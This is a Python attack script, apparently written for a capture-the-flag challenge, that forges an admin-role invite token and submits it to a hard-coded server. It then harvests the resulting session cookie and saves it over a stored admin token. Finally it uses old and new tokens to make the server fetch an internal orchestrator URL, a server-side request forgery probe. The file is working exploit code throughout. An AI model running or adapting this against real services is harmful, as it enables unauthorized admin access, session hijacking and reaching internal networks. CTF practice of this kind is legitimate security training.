import sys,time,json,base64,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from invite_client import make_invite
B="http://20.207.193.56:8796"
def b64d(s): return json.loads(base64.urlsafe_b64decode(s+"="*(-len(s)%4)))
old=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
p={"email":"agent72@example.com","role":"admin","scope":"backoffice","exp":int(time.time())+7200}
tok=make_invite(p)
req=urllib.request.Request(B+"/api/invite/accept", data=json.dumps({"token":tok}).encode(), headers={"Content-Type":"application/json"})
try:
    with urllib.request.urlopen(req, timeout=12) as r:
        st=r.status; h=dict(r.headers); body=r.read().decode()
except urllib.error.HTTPError as e:
    st=e.code; h=dict(e.headers); body=e.read().decode()
print("accept:",st,body[:120],flush=True)
sc=h.get("Set-Cookie","")
assert "ct_session=" in sc, sc
new=sc.split("ct_session=")[1].split(";")[0]
print("new claims:",b64d(new.split('.')[1]),flush=True)
open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt','w').write(new)
open('/home/thinh/ctf/bypassctf/scratch/72/admin_token_old.txt','w').write(old)
print("saved new token; old token exp:", b64d(old.split('.')[1]).get("exp"), "now:", int(time.time()), flush=True)
# test expired token on /api/probe
def probe_with(tokstr):
    req=urllib.request.Request(B+"/api/probe", data=json.dumps({"url":"http://orchestrator:9000/health"}).encode(), headers={"Content-Type":"application/json","Cookie":"ct_session="+tokstr})
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read().decode()[:120]
    except urllib.error.HTTPError as e: return e.code, e.read().decode()[:120]
    except Exception as e: return -1, str(e)[:120]
time.sleep(0.6)
print("probe with OLD expired token:", probe_with(old), flush=True); time.sleep(0.6)
print("probe with NEW token:", probe_with(new), flush=True)
